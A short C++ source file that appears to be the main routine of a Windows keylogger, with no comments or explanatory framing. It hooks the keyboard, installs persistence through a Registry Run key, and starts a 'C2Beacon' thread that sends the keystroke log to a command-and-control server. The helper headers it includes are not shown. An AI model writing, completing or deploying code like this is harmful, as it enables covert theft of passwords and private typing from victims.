#include <windows.h>
#include <iostream>
#include <thread>
#include <keylogger.h>
#include <persistence.h>
#include <comms.h>

#pragma comment(lib, "User32.lib")

int main(int argc, char* argv[]) {
    Keylogger kl(L"VandeVen");
    wchar_t exePath[MAX_PATH];

    if (!getPath(exePath, MAX_PATH)) {
        std::cerr << "Unable to get exe path." << std::endl;
    }

    if (!WriteRegistryRun(exePath)) {
        std::cerr << "Persistence via Registry Run Key failed." << std::endl;
    }
    
    std::thread getMsg(&Keylogger::KBHookThreadProc);
    std::thread C2Beacon(beaconLoop, Keylogger::logPath);

    getMsg.join();
    C2Beacon.join();

    return 0;
}